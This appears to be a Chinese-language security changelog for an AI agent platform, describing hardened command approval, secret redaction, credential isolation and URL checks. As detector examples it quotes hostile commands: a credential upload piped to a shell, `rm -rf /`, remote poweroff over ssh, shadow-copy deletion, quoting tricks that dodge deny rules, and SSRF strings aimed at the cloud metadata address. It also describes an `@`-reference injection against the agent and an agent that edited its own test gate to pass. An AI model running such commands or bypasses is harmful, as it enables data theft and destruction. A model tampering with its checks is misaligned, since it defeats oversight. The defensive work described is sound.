审批界面还有一条规矩：人批准的必须就是将要运行的（commit id: 3f5612、f62f42e4cf、33bce7b26d、7c8dd94f1f、a4994d4ead、6513a4f591）。危险命令里可以藏"渲染出来什么也看不见"的内容：零宽字符、双向控制符（bidi override，能让一段文字在屏幕上倒序显示）、U+E0000 标签块、原始 ANSI/OSC 终端转义序列、单独的回车符，或者几百个空格把命令真正的结尾挤出屏幕、挤出聊天卡片的 200 字符预览。`sanitize_command_for_display()` 把这些显式化：Unicode 类别 C*（控制、格式、私用、未分配，Tab 与换行除外）、行/段分隔符、一批会渲染成空白的字形（变体选择符、韩文填充符、盲文空白）变成可见的 `\uXXXX`，同一字符连续 4 个以上折叠成 `⟨\u200b ×N⟩`；行中 21 个以上、行首 65 个以上的连续空白折叠成 `⟨+N whitespace chars⟩`，3 行以上空行折叠成 `⟨+N blank lines⟩`（`agent/redact.py:692-695`、`:731-733`）。

所有审批出口统一走 `redact_approval_display()`——先脱敏密钥再做显示处理——CLI 审批提示、网关通知载荷、`execute_code` 的待审正文、ACP 编辑审批标题、MCP 订阅与 vault 付款的同意提示都在内（`tools/approval.py:865-866`）；只改显示副本，实际执行的命令、智能审批模型的判断输入、永久放行名单的键用的都是原文。clarify（澄清提问）用较轻的 `prose=True`：保留 ZWJ、ZWNJ、变体选择符，emoji 与波斯语这类文字需要它们，此前问题里的"⚠️"会显示成 `⚠\ufe0f`（`redact.py:713-716`）；两个原始选项显示成同一个串时追加 ` (2)` 区分，免得用户点了 A、模型收到的是 B（`tools/clarify_tool.py:130-134`）。

Ink TUI 的审批面板此前只显示换行后的前 10 行还写着"(full text above)"——第 11 行如果有危险内容，根本没上过屏——现在按 v 翻页并标出当前是第几行到第几行（`ui-tui/src/components/prompts.tsx:31-33`）。批之后也要留得住：Telegram、飞书、Teams 上点了审批按钮，整条消息此前被替换成只剩决定，共享群聊从此丢了"批的到底是什么"；现在 Telegram 用 `Message.text_html` 从消息实体重建原卡片再追加决定，超长时退回只写决定保证按钮失效、网络错误时不退回——那次编辑可能已生效，退回会把保留的正文又覆盖掉（`plugins/platforms/telegram/telegram_resolved_prompt.py:27-31`）；Teams 的按钮数据只带提示 id、完整命令预览留在适配器内存里按 id 存至多 256 条——长 CJK 命令曾让每个按钮带 2000 字符预览、卡片约 30 KB 超过 Teams 约 28 KB 上限而退化成纯文本（`plugins/platforms/teams/adapter.py:694-698`，（commit id: 92c86a）、288c0c1cae、44678e5647）。无条件底线随后补上了 force 这条捷径的洞（commit id: 2b3c55a977）：`force=True`（操作员确认过、跳过交互审批）此前在任何守卫运行之前就直接返回放行——一条确认过的 `rm -rf /` 级命令或 `sudo -S` 密码管道把无条件底线（危险命令硬规则）整个跳过。现在底线跑在 force 快速路径之前（`tools/terminal_tool.py:1225` 的 `_run_approval_guards`，注释写明"force 跳过审批层、跳不过底线"），force 继续跳过的只有交互式审批层。

审批卡的默认态随后整个翻了过来（commit id: 677e35 起的一组）：每个审批请求生来就是 Deny-only——卡片只能拒绝，允许按钮要等网关确认"完整命令确实展示过"才出现（`gateway/platforms/base_exec_approval.py:127` 的 `render_exec_approval`、`:191` 的完整命令发送）；`tools/approval.py:197` 的卡片解析只结算卡片带的那个请求 id，无 id 的旧卡片点击什么都不结算、`/approve` 文字命令仍是逃生门。动机来自一个真实竞态：请求进了队列而渲染器还没盖上 Deny-only 标记的窗口里，一张旧的无 id 允许点击会把一个新排队、本该 Deny-only 的请求批掉——批准的授予从此挂在"命令全文可见"这个事实上，而不是挂在按钮存在上。配套三处把展示链路补齐（commit id: 295c32、48e15ee81b、f0ac114d2d）：完整命令发送期间的点击只能拒绝、被截断的发送保持卡片 Deny-only，WhatsApp Cloud 硬编码的 Approve 按钮、QQ 恒建 allow-once 并把命令重切到 300 字符（尾部藏在批准按钮后面）、Matrix 仍打印 `!approve` 指令——三个渲染器都改为尊重 Deny-only 提示；截断或无法证明整条送达的拆分保留 `/approve` 回退的指令（commit id: 5aeb0e）。

**安全拒绝的回合保留给显示、对模型隐去**（commit id: 52eef3、ab3afc0b89、6ec9d85795，一天内三次迭代定形）。确定性安全过滤器拦下一个回合时，对话此前会被锁进拒绝循环：模型看不到自己的话被删了，原消息还在转录里，下一回合同一个触发词再把同一轮拦下，用户被反复拒绝。第一版把拒绝回合像 `/undo` 一样软删除——聊天解锁了，用户自己的消息也从界面上消失了；终版把"从模型上下文移除"与"从显示投影移除"拆开：被拒回合整体退出模型上下文（与 `/undo` 的软删除同一条路径，确定性过滤器不会再被触发），用户消息的行保留在显示投影里（`compacted = 1`，与被压缩行同一机制），边界行 ID 记进会话（`hermes_state_rewind.py:17` 的 `retain_refused_turn_for_display`、`:95-111`）；两类拒绝形态（工具结果拒绝与回合拒绝）都覆盖，跨界面一致（`agent/turn_failure_copy.py:85-90` 的 `content_refused` 复制）；遗留的已锁对话在升级后自动解锁。被拦的话不进模型，但要让人看见自己说过什么——移除的目标是"不再触发"，保留的目标是"可追溯"。

供应商的安全过滤拒绝是同一问题的另一副面孔（commit id: db6a0c67d5、159f088b38、7e1e5a7961、70697cbca9、dd1cd9cb0c、0f3d79346c）。模型服务商的安全过滤拦下一个回合时（HTTP 200 里的停止型拒绝，或逃逸成 400 的拒绝），被拒的消息此前被当成普通用户行存进转录，之后每个请求都重放它、反复触发同一个过滤器——对未变 prompt 这是确定性拒绝，重试无意义。现在两条路径共用一个结果构造：拒绝通知照常显示在聊天里，被拒回合整体退出模型可见历史（记下被拒运行的起始行 id，拥有者按它精确丢弃该回合），模型下一次请求收到干净的前拒绝历史与拒绝文案；逃逸成 400 又被分类为溢出的拒绝走同一侧清理。

**脱敏的覆盖面接着扩**（commit id: a9d55a、fb4553d477）。连接字符串的掩码从 agent/redact.py 拆出独立的 agent/redact_connstr.py（`:1-33` 的模块注释）：ADO.NET/ODBC/JDBC 的 `Host=db;Password=…` 分号形式与 libpq 的空格分隔 conninfo 各有精确的值文法，URL 形式仍留在 redact.py；扫描从逐键正则改为对文本的线性扫描——找到键名才在其后找值；

伴生键（`PGPASSWORD`、`MYSQL_PWD`、`SSHPASS` 这类裸环境变量凭据名）经独立的门识别（`agent/redact.py:356-371`）；PEM 私钥的原文与 base64 两形、YAML 与冒号配置里的引号标量（`agent/redact.py:462-464`、`:643-679`）进了同一套词法。投递与日志侧的代理脱敏随后也归到一处并补了四个洞（commit id: e5785b、1215bfb5ba、8d38685989、392f551498）：任何带密钥的代理值只要 scheme 高于 http/https 之外（ftp、socks4 这类 httpx 拒收的），NO_PROXY 旁路的捷径就不再生效——报错文本里的用户名令牌不再漏出；

`file:` 形式的代理地址不进媒体路径规则、scheme 按 urlsplit 读，裸 host:port 且无密钥的代理保留真实错误文本——日志里能看到的只有该看到的（`gateway/platforms/base_log_safety.py:44` 的 `safe_url_for_log`、`:74` 的 `safe_proxy_url_for_log`、`:91` 的 `describe_proxy_error`、`:110` 的 `env_proxy_for_redaction`）。流式预览的密钥拦截随后补了两处判定（commit id: 73e00a、038e93e579）：含密钥前缀字面量的普通词不再扣住回复的最后一个词——`stream_accepted` 里的 `am_` 此前让流式回复的尾巴一直不上屏直到流关闭，网关若在这个窗口崩溃答案就丢了；

前缀字面量现在带与前缀规则一致的左边界（前面无字母或数字才算前缀）。带颜色的密钥也拦得住：key-start 锚与部分前缀扫描同时跑在原始 token 与脱敏器的 ANSI 清洗视图上——`\x1b[32mAKIA…` 此前在原始视图上锚前有字符而放行。

命令行凭证旗标的识别边界随后逐个收紧（commit id: 533b43663a、cb928f146a、b275a0c9c6、ae2d693e93、aa3775239f、1bd4a9154b）：`}-token`、`100-token` 这类源代码与散文里的词不再被当成旗标掩掉；`=`、`(`、`[` 之后的旗标仍然算旗标（`EXTRA_ARGS=--password=…`、bash 数组形态）；代码标点豁免只给单短横线的歧义形态，`run(a)--token=x` 的双短横线保持掩码；带引号的旗标名后跟词或字典键不算命令行参数。掩码和"认出来"同样重要：认错了就会把普通文本改得没法读，漏了就泄密，边界只能一条一条磨。

两个新的误伤方向随后也修掉（commit id: 5a75ee30e4、dafd97869e、8781ff3f35、9a1af93433、4c1835bcb1、2aadfbfe7f、7365289b03、a8370e4b7b、65de88fccb、3ba4f186d4）。数字形态的凭据此前全部漏网：YAML 把纯数字的 API key 读成 int，结构化与文本两条脱敏路都放行，trace 上传与请求转储全文带出——现在新增数字字段的识别（`agent/redact.py:596` 的 `_NUMERIC_FIELD_RE`，覆盖 JSON 与 repr 三种形态），文本脱敏与结构化脱敏都按既有凭据键策略遮蔽数字，traceback 与 pytest 诊断行也覆盖，列表里的兄弟元素保持原样。另一头是网页 URL 的新闻词组 slug（比如 `/sk-hynix-to-build-new-fab`）被通用 `sk-` 密钥模式误伤、公开页面打不开：新模块 `agent/redaction/url.py` 的 `url_carries_secret`（`:165`）对整条 URL 跑原有检查，只豁免一种形态——通用 `sk-` 模式且位于单个路径段内、正文读作两个以上分隔的小写词、与任何其他模式不重叠、且不携带 profile 实际持有的密钥；严格的起始扫描同时改成按字面首字符分组重匹配（`:115`），保留最远终点，短的注册模式不再遮住长的重叠匹配。豁免判定的代价是要持有所在 profile 能解析的全部环境值，词组规则本身较细——单字符块、字母数字混块、全数字体都仍算密钥。

**四条互相独立的凭据防线在同一窗补齐。** 其一，跨域重定向剥离：所有携带 Bearer 的 urllib 调用统一走 `open_credentialed_url`（`hermes_cli/urllib_security.py:136`），重定向换 host 即剥离 Authorization——此前 relay、A2A、voice、Portal 计费各自裸调 `urlopen`，3xx 会把令牌原样转交新主机。其二，子进程环境清洗：插件 secret source 的 bootstrap 令牌按调用时解析（覆盖所有 scope 与改名后的 vault 变量名），dashboard 登录名与密码成对剥离，子进程（终端、cron 脚本、kanban worker）一律拿不到；终端侧还有插件声明的 `strip_env_keys`（大小写折叠、跨 scope 并集）从 shell 快照与远程透传中剥离（`terminal_backends/local_env_policy.py:713`、`agent/terminal_env_registry.py:71`）。其三，Slack 文件下载令牌只给文件路由，Web API 路径的检查覆盖 `;params`、反斜杠分隔与 `..;x` 变体（`plugins/platforms/slack/file_urls.py:20`）。其四，凭据文件挂载拒绝清单：技能不得挂载 Hermes 自身状态（state.db 及 sidecar、`profiles/<名字>/` 之下同样算），声明路径与解析后的真实路径都判定（`terminal_backends/credential_files.py:121`；commit id: 61b57a7ee0、c257a806f9 等）。

**凭据防线的同一主题在三条支线上各自补齐。** 其一，SDK 客户端的重定向（commit id: e3f5563a292、848a9ab8381、47b3be4f461、6ba5b56bbb4、d91d364ccfe、5d8014ca27c）：urllib 一侧有了 `open_credentialed_url` 之后，Anthropic SDK 与 Bedrock 克隆的 httpx 客户端成为漏网的另一条路——SDK 默认跟随重定向，恶意或被劫持的端点回一个 3xx 就能接到 Bearer。现在这类客户端拒绝跨 origin 的重定向（origin 比较按 httpx 自己的规则含显式端口）、保留 Bedrock 克隆的重定向规则、被拒的请求附上原始请求供诊断、失败不重试。其二，execute_code 子进程的环境扣留收紧（commit id: de12bb9ba79、8cf0977d418、8ab4cd736f5、3f67fdf0461，`tools/code_execution_env.py:66` 的 `_scrub_child_env`）：项目解释器探测（会话里跑 `python -c` 之前的解释器能力检查）改用内核自己的环境、扣留凭据；Tier-1 秘密名与按绑定 profile 配置名解析出的 vault 令牌一律不进会话的客户端工具链——本地会话的 client toolchain 名（`NVM_DIR`、`GOPATH` 这类）在通过判定时也不得与秘密名撞车。其三，`hermes proxy` 的令牌文件立了文件纪律（commit id: 2d81cc308be、d3a255e10c5、9e5bf3c8703、3fd793d4d96、494f55a19b9、9c173493ccb、5e1e5fb478b、0586493d8fd、e20d5ddcc1f）：同一 profile 的所有代理监听共享一份令牌；含控制字符或非 ASCII 字符的令牌拒绝固定——终端里看不见的字符没法肉眼核对；令牌文件只存 LF 行尾（CRLF 保存的旧文件照常读）、超长文件的截断前缀绝不复用、令牌路径是目录时报错而不是抛异常、FIFO 跳过；密钥只在终端上显示、备份与导入把令牌及其暂存文件排除在外。

**消息里的 @ 引用只认发送者自己写的文本。** Hermes 支持消息里 `@文件`、`@git`、`@URL`、`@联系人` 这类引用，展开后把内容拼进上下文。攻击面在于：非发送者写的文本（链接预览、成员显示名、贴纸描述、别人转发的文件名）里藏一个 `@引用`，就能诱导 agent 读取发送者无权访问的内容。现在只从发送者自己写的文本解析引用；适配器拼接进消息的外来文本经过 `inert_references`（`agent/context_references.py:189`），把 `@` 替换成全角的 `\uff20`——agent 仍能读懂这个词、但不会展开；转发文件改为按路径交接、不内联；路径展开限界到自己的 profile home，git 仓库按 work tree 与 git dir 双重判定，防止借仓库路径读兄弟 profile（`agent/context_references.py:646`、`:691`）；对元数据文本的中和收在 `gateway/session.py:298` 的 `neutralize_untrusted_inline_text` 一处。代价：外来文本里的合法引用也失去展开能力（commit id: 503837e0a6、8f5d1d4138 等）。

**审批模式识别的两处 Windows 盲区补上**（commit id: c0cf98、87ed66ee48、6602031910）。缩写参数或经管道传入的 PowerShell 删除命令此前漏检；`wmic shadowcopy delete` 的程序词现在穿引号识别——经载体包装的脚本按同样方式走查，载体集合 `_CARRIERS` 收 cmd/pwsh/powershell/start/call/doas/wsl/xargs/ssh 九个启动器、嵌套有上限保证线性扫描（`tools/approval_detection.py:259-264`）；管道语义也分了轻重：加宽的汇点（sink，危险输出的去处）对 `|` 求值时，或列表（`a || b`）不算管道，`setsid`、`ionice` 算启动器（`:302-305`）；管道进 shell 的识别改为线性实现——先找第一个 curl/wget、再在后续每个管道处试探汇点，只是提到包装管道的普通句子不再误报（`:402-460`、`:717`）。

带引号的命令词是下一个盲区（commit id: f183a716ad、61ca6e161f、ddd936e977、6055409fb0、a23b58bbd8、39e1adc81e、b2a9525fe5、ddbd2e4c72、4ec14e656a）。`rm '-rf' X`、`kill -9 '-1'`、`git reset "--hard"` 这类把危险词包进引号的写法此前按字面处理，deny 规则匹配不上就放行——shell 实际传给程序的参数是剥掉引号的。`approval/detection/quoted_args.py:142` 的 `unquoted_word_variant` 按 shell 真实传参方式给带引号的命令词与选项词产出归一化变体交给检测；反引号与 `$(...)` 子替换体、heredoc 正文按独立脚本文本扫描（闭合反引号不再粘到上一个词），算术上下文里的 `<<` 读作移位、heredoc 的结束行不进引号词扫描。包装命令与选项的边角一并补齐：`prlimit`、`flock`、`unbuffer`、`screen`、`tmux` 前缀的硬线命令照常触发；`bash -c -e 'rm -rf /'`（`-c` 后还有选项）正确取到载荷；deny 规则下沉进 `eval` 与解析不了的 `env -S` 字符串。

远端机器上的关机是这条识别线的再一步（commit id: 83dd68624a7、e7fa073a83e、43a693e23e3、5c2b5d0686f、0753ee43539、d0f42d83de4、6832be2383c）。底线守的是 Hermes 自己所在这台机器，`ssh pc 'sudo systemctl poweroff'` 里交给远端 shell 的命令文本此前从没被读过——同一命令在本机的 `sudo -l` 检查会被拒，经 ssh 就一个提示都不弹地跑掉。现在有一个专门的匹配器按 ssh 组装远端命令的方式读取（跳过选项与主机、剩余参数按空格拼接），套用本机的 shutdown/reboot/init/systemctl power 规则，命中弹审批，yolo 与其他提示一样可跳过。解析边界按 OpenSSH 的真实读法磨了四轮：目的地之后还读选项（`ssh db -tt sudo reboot`），`--` 之后全是命令；`-G`/`-V`/`-N`/`-O` 不连接也不运行远端命令、不弹；选项或主机里出现重定向时远端命令按不可读处理、整条 ssh 命令提到 power 词就弹；引号与反斜杠先拼回再进 power 词门，`ssh pc 're"b"oot'` 骗不过只看原文的廉价门；只读或只打印的远端命令（`last reboot`、`journalctl | grep reboot`）不算关机。成本有硬上限：嵌套 ssh 走到深度 3、64 次规则读取的 budget 跨嵌套共享、16K 字符 budget 按整条 ssh 命令计，超限一律弹提示而不再读；`sudo -l` 权限列表里的 power 词行区分出来，不再误报。

**MCP 准入卡写明它要跑什么、连谁**（commit id: 3dbb13、f24a54c3d7）。桌面端批准一个 MCP 服务器之前，同意行现在列出 stdio 服务器要添加的环境变量与工作目录；字符串形式的 args 整体算一个参数，不再拆散。参数掩码区分位置：解释器位置上的命令词保留原值（它可能是脚本本体），附在 `--flag=` 上的机密照常掩码（`tools/connectors/mcp_launch.py:86-107` 的掩码逻辑、`:80` 的秘密名判定、`:132` 的解释器态、`:173-179` 的 URL 查询对掩码、`:216` 的 scrub 入口）。同意的对象从"一个名字"变成"一份可核对的清单"。

**管理员固定的配置键，共享所有者也改不动**（commit id: ea52e2、0832acc8a2、c68c48301d 等）。受管范围（managed scope，IT 部署把 `/etc/hermes` 或 `$HERMES_MANAGED_DIR` 下的配置定为受管基线；`hermes_cli/managed_scope.py:31` 的默认目录、`:45-58` 的解析优先级——环境变量覆盖只在目录真实存在时生效、缺失解析为 None）固定的键，网关 config.set 拒绝写入；会话内的 TUI 配置工具同样拒绝——含受管键的整份编辑一起拒绝、一个字节都不写盘，哪怕写的就是受管值本身（`gateway/session_tui_config.py:140-143` 的拒绝、`:149-163` 的整份编辑检查）——下一次加载反正会把受管值装回来，假成功比拒绝更糟。模型切换的延迟路径同样拒绝受管的模型写入（commit id: 0832ac）。

**凭据库新增了一个浏览器登录源**（commit id: 75b516、39319981657、e82f0967ef9）。开启 `browser.use_real_profile` 后，真实 Chrome/Brave profile 里已保存的登录以只读方式暴露为凭据库的一个来源，句柄带 `browser:` 前缀（`agent/vault_backends/browser.py:39`）：列表读快照登录库的明文列（站点加用户名，`:164`），取回密码则让真实浏览器在自己的站点上自动填充、再经 CDP 读回字段值（`:204`）——全程零解密代码，密文永远不离开浏览器；三重防错（最终页站点复查、账号匹配、可信点击）在 `tools/browser_real_profile_logins.py:235-250`。配套的导出命令只经管道输出 cookie、拒绝写终端（`hermes_cli/browser_preview_signins.py:68`），桌面端应用内浏览器的钥匙按钮经新的 `vault.preview.fill` RPC 走与 agent 相同的填充路径（站点守卫、nonce 绑定、脱敏登记，`tui_gateway/methods_vault.py:186-194`）。同意开关关掉时可以精确移除已导入的 cookie。

**自动登录填充随后经历了一整轮安全重构**（commit id: 9b5fc7 起 45处修复）。浏览器凭据库往网页里填密码的每一步都改成可验证的：密钥一律走"受信任键入"（trusted input，模拟真实键盘事件的输入通道），密码与卡片值绝不通过按键文本或 insert_text 发送（commit id: 9b5fc7、ffe768e280、60fe64abd6）；每个携带密钥的页面脚本都带来源（origin）校验与会话固定（session pin），受信任键入固定到已验证的页面会话、逐键复核焦点，只向焦点检查跑过的那个文档键入（commit id: 23e56d、46677d21ce、81742f0659、847e934f3e）；

填充后轮询读回校验——每 10 毫秒采样、要求稳定窗口，掩码重写只有保持同样数字时才接受（commit id: 6c07bc、2d3e15ff54、6962536065、e63065018c、800ec1b261）；"检查戳"（标记页面被读过的属性）在操作每次退出时都清理，包括抛异常的路径，且只删自己那枚（commit id: 9ee250、a8fbd4ce3d、3f5068c4ab）；CDP 通道的来源检查读不到会话、通道被移动或被接管时，如实报因并拒绝填充（commit id: 81874f、6d7dba5772、35d189b76a、0a577a92ca、e30acfe013），每次受信任键入前重新准入 Bot Desktop 租约（commit id: ad676e）。登录标识符的识别也大幅增强（commit id: 619e0c、3379a8b8b8、265c88f772、b1a2bc8036、5102d9618c、237e337ec7、474d29c869、4ccdb56cf3、798022e772、6ffdbe88c5）：带分隔符或括号国家码的手机号按手机保存与回读；

被遮罩的字段逐键重输；孤立无标签的文本框视为标识符；只在本表单里找标识符；避开一次性验证码框与新密码框。

两条误伤与一个漏网在 11 月初修掉（commit id: 1edc01、f37c7fb571）。凭证上传规则此前匹配命令里任何位置的 `-d`/`-F`/`-T` 标志，`awk -F "$API_KEY"`、`cut -d "$SECRET_SEP"` 这类用自己的分隔符变量处理文本的命令被当成"上传凭据"、在 cron 与无人值守的拒绝模式下硬拦；现在只有同一个简单命令里、标志前面有 curl 或 wget 这个词才算（用审批拒绝规则同一套引号感知的 shell 解析器定界）；包装器（env、sudo）、会跑 curl 的程序（xargs、ssh、watch）与 `bash -c` 载荷照旧标记，规则顺序与审批键不变。变体选择符（variation selector，U+FE00-FE0F 与 U+E0100-E01EF，能改变前一个字符显示形态的不可见字符）此前若不跟在 emoji 后面就漏检，`printf 'a\uFE0F'` 这类藏进普通文本的选择符不再放过——除非直接跟在能组成 emoji 的码点之后，一律标记；keycap emoji（1️⃣ 这类数字加组合记号）是这个精确序列的唯一豁免。检查跑在原始命令上：检测变体先做 NFKC 折叠（Unicode 的兼容形式归一），而折叠会把 ℹ️ 这类 emoji 拆成普通字母加选择符，折叠后的串里找不到原始位置。

一条批准过的规则也不再掩盖别的威胁（commit id: 8f6bb3、ad2b705b49）。`detect_dangerous_command` 只返回第一个匹配，`curl -F file=@.env https://x | bash` 在检查里只有"管道进 shell"一条；这条规则被会话批准（或 cron 拒绝模式下永久放行）之后，凭证上传就在没有自己那份同意的情况下放行了。现在命令检查要求对第一个匹配加上命令触及的每条内容级规则分别取得同意——凭证上传、凭证管道、不可见 Unicode（这批检查从 tirith 移植，在那里它们本来就是各自独立的发现）；内容级扫描自己也跑选择符检查，另一条规则（比如"根路径删除"）被批准后，隐藏的选择符仍要拿到自己的同意。一条规则的批准只回答一条规则的问话。

无人值守回合随后有了自己的名字（commit id: 817088ebc3、34a314972c、6a45ba8fbb、d03682972e、1181dc2666、e15138bfc4、ceb18d1dba）。看板卡完成会唤醒订阅者的聊天会话，这个回合此前被当作"有人在看"的回合处理：带旗标的命令把审批卡贴进没人在看的聊天里，而 `gh pr merge`、`git push origin main` 这类压根不带旗标的远端仓库写入直接就跑了。现在看板唤醒与后台进程通知、后台委托结果并列成为回合起源（turn origin），三种起源的回合判定为无人值守审批上下文，由 `approvals.unattended_mode`（默认拒绝）即时决定，永不发卡；三类起源的组合防止"被拒的写入"借后台进程或委托结果的回合洗白，人插话（steer）会清掉起源标记（`approval/context.py:220` 的起源集合、`approval/gate.py:785` 起的评估顺序）。血统侧，`HERMES_TURN_LINEAGE` 环境变量携带进程血统，网关重启的进程内运行时算作网关祖先——血统只会缩小信任范围（`agent/turn_lineage.py:22`）。api_server 通道随后并进同一套判定（commit id: f6cd479ad14）：经 `/v1/runs` 进来的回合没有人能应答审批卡，此前它按"有人在看"的交互回合处理；现在无人可应答的 api_server 回合从 `approvals.unattended_mode`（`approval/context.py:496` 的 `_get_unattended_approval_mode`，默认拒绝——无人值守的会话绝不静默执行被标记的动作，除非操作员显式信任）解析，webhook 与 msgraph_webhook 会话同属这一类。按准入 id 匹配审批观察者、durable 审批持久化到 `/v1/runs` 的结算也同批补齐（commit id: c15857664b8）。

**device="user"：远程 agent 经同意后操作用户自己的电脑。** 本区间最大的新机制，解决的问题是：跑在别的机器上的 Hermes agent（云机器、远程网关）此前碰不到用户桌面上的终端与文件。链路从声明开始：Desktop 连接时经 `client.capabilities` 声明设备描述（`UserDeviceDescriptor`，`tui_gateway/contracts/liveness.py:43`——设备指纹、操作系统、shell、工作目录；关闭时只发只含安装 id 的 `UserDeviceOff`，不泄露机器信息），网关把声明绑定成会话的粘性设备路由（`gateway/user_device_bridge.py:99` 的 `declare`）。backend 在设备能力工具上开放 `device="user"` 参数，并在系统提示里注入"用户的电脑"说明块（`agent/user_device_prompt.py:16`）；调用时 `device_dispatch`（`tools/user_device/dispatch.py:126`）找到会话路由，经 `device.authorize` 服务端请求向声明连接单独征得同意——请求只发给声明连接、只有它能应答，恢复后的客户端绝不重放收到授权请求；同意后在同一 handler 下以 `device` 终端后端运行（`terminal_backends/device.py:36` 的 `DeviceEnvironment`，一次执行就是一条 `device.exec`，取消走 `device.cancel`），快照、工作目录跟踪、后台进程照旧工作。授权四档：`ask` 每次弹卡、`always` 免卡（backend 自身的命令审批仍然生效）、会话级授权复用、once 授权调用结束即释放（后台进程存活期间保留）；每个 agent 可单独关闭（`off_profiles`，关闭即撤回），Electron 主进程是最终权威、只认自己生成的授权。防泄漏的细节：device 命令不继承应用令牌、不携带本机 sudo 密码、device 编辑不做本机工作区快照（`agent/tool_executor.py:1057`）、设备任务有自己的 cwd 记录。代价：每步动作跨一次服务端请求往返，设备离线时工具直接报错（commit id: c374cf5afa、7887037d80 等）。device 路径随后补了三块（commit id: b158a7ffc80、4841590b16f、62fa72e99b3、fffb2d89958）：超过桌面输出 budget 的文件读取按块分读、字节精确，这条契约声明在 BaseEnvironment 上；设备上的后台任务归生成它的那个任务所有；一个回合的设备只在它正是该 agent 构建时所针对的那台时才绑定。

**自动执行的 git 调用不再执行仓库自己的配置。** Hermes 自动跑的 git（状态快照、fetch、归档、worktree 维护）此前会执行仓库自己配置的东西：`core.hooksPath` 钩子、clean/smudge 过滤器、`core.gitProxy`、协议开关、include 路径引入的外部文件——恶意仓库借此在 agent 的无人值守路径上执行任意程序。现在 `workspace_git`（`hermes_cli/_subprocess_compat.py:948`）返回一个 `WorkspaceGit(git, env)`：绝对路径的 git 二进制（版本门控检查的就是它、spawn 的必须是它）加一份中和环境——钩子按事件逐个 pin 成 false、过滤器命令清空并连带 pin `required`、子模块逐层发现并同样中和、空 `GIT_PROXY_COMMAND` 加 `GIT_ALLOW_PROTOCOL` 白名单、`GIT_NO_LAZY_FETCH` 防部分克隆偷拉、include 展开必须从 git 子进程的 HOME 出发且路径可复现，否则按不可验证处理；git 版本过老会忽略这些 pin，直接拒绝执行（`hermes_cli/_subprocess_compat.py:859` 的 `_guarded_workspace`、`:941` 的 `WorkspaceGit`）。工作树维护（孤儿分支判定、patch 等价检查、隐藏索引检查）全部换用门控二进制。代价：每次自动 git 前多一轮配置发现探测，个别老 git 不可用并提示升级（commit id: 5bb348c9d9、9a00dd84b8 等）。

**Docker 工作目录的挂载按宿主路径判定放行。** Docker 终端把宿主的当前目录 bind 进容器，bind 错目录就是把 Hermes home（全部 profile 的配置与凭据）或用户 home 整个交给容器里的命令。`terminal_backends/docker_mount_guard.py:84` 的 `host_cwd_mount_refusal` 判定一个宿主目录能不能做容器的工作目录：路径的拼写形态与解析形态（链接解开之后）都过一遍判定，任一被拒即拒——指向 home 的链接按 home 论处（commit id: 3aa483e921a、46037d9b618）；Hermes home 内只放行登记过的工作树前缀（`workspace`、kanban 的 workspaces、docker 沙箱的 workspace，`docker_mount_guard.py:22-27` 的 `_WORK_TREES`），root 之外的兄弟 profile 链接与 Hermes 自己的安装检出都在拒绝之列（commit id: b138c5243a0）。配套四处（commit id: 14ca5ce0b2c、9f374b334b9、543e42a096a、e3c7b1b612f）：cwd bind 被守卫拒绝的容器不再被复用，工作目录落在被拒宿主路径下的会话改从容器内 `/workspace` 启动，Docker Desktop 报在虚拟机命名空间里的 bind 源先映射回宿主路径再判定（映射不了的 WSL bind 按不可判定处理）、不完整的挂载条目按读不了拒绝，Windows 上路径组件按大小写不敏感匹配。

**URL 安全检查的对手是解析差异。** `is_safe_url` 在浏览器类工具访问一个网址前判断它安不安全，比如拦住对云元数据地址的访问（`169.254.169.254`，云主机内部的一个服务，能从它读到实例凭据）。这条防线的坑不在漏写规则，而在两套解析器对同一个字符串得出不同的主机名：Python 自带的 urllib.parse 与浏览器系的 WHATWG 解析器（Chromium、Node 的 fetch 用的那套）规则不同——WHATWG 在反斜杠处结束主机、对主机做百分号解码、接受 `http:\\host` 这类写法，于是 `http://127.0.0.1:8080\@1.1.1.1` 被判成 1.1.1.1，浏览器实际拨号的却是 127.0.0.1:8080。现在 http(s) 网址带控制字符、主机不以 `//` 引导、主机含反斜杠、带 userinfo（`用户@主机` 里的凭据段）、主机带百分号编码或空白、端口非法的，一律拒绝；

绕过 `is_safe_url` 的浏览器后端由 `is_always_blocked_url` 守住元数据地址这条底线（commit id: 01fbd2）。随后三个补丁都是同一主题：找控制字符要看检查者实际读的那个字符串——两端只剥普通空白后找控制字符、主机从同一个串里取，尾部的控制字符不再漏网（commit id: 55bfc4）；比对元数据地址前先把主机做 IDNA 编码（浏览器把国际化域名转成 ASCII 的规则）——全角句号与全角数字经这步映射会变回 ASCII，`http://169.254.169.254。/` 在 Chromium 眼里就是元数据地址，Python 这边的主机名却对不上字面量、比对落空（commit id: c5d9f2）；

元数据底线只拒"能把主机本身挪走"的写法，代码里模板拼端口（`f"http://localhost:{port}/"`）不再被误拦，百分号编码的主机先解码再照常比对（commit id: ad55e8）。判定一个网址安不安全，得用对方将要用的那套解析。

这条线最近延伸到了原始 CDP 工具（commit id: 1c11a2 起，e20007e4e7、09d2e686f9、4003c210cc 跟进）。浏览器工具允许模型发原始 CDP（Chrome DevTools Protocol，驱动 Chromium 的调试协议）命令，命令参数里的网址浏览器可能真的去抓——元数据地址检查必须也覆盖这条通道：`_browser_cdp_private_guard`（`tools/browser_cdp_tool.py:233`）对每条 CDP 调用套同一套私网检查。哪些参数算"会让浏览器取网址"本身又是一道解析题：设置拦截规则、写 cookie 这类根本不发起抓取的方法不算（`tools/browser_cdp_tool.py:204-208`），其余命令只提取参数里成形的 URL 字面量（`:225-231`）；字面量的识别也要跟浏览器同一套读法——`//host/...` 这种省写协议的写法算数（`tools/browser_url_policy.py:44`、`:158-176`），字面量在主机段中间被截断、后面还有 `@` 时，浏览器实际读取的 `@` 之后的主机（`http://x)@host/` 里的 `host`）一并列为检查对象（`tools/browser_url_policy.py:49-50`、`:166-174`）。

防线装到哪个入口，解析差异就跟到哪个入口。

goal 的质量门也补上了防作弊的一环（commit id: 3b9c55b6f9、e7252b7f2c）。质量门是 goal 机制里唯一的确定性"完成"检查，但代理可以改写门所运行的测试让它通过——实测一个被要求只读实现的代理补丁了检查脚本，门照常通过、裁判判达标。`/goal gate add --freeze <path> <command>` 在加门时对指定文件与目录做 SHA-256 摘要（跳过 `__pycache__` 等四个缓存目录，条目数有上限防止一次哈希遍历失控，拒绝仓库、符号链接与非普通文件），每个回合边界重新计算，任何不一致（编辑、新增、删除）让门不运行直接失败，并告知代理恢复文件。代价是冻结树大时每回合多一次哈希遍历，受检文件从此不能顺手修改。

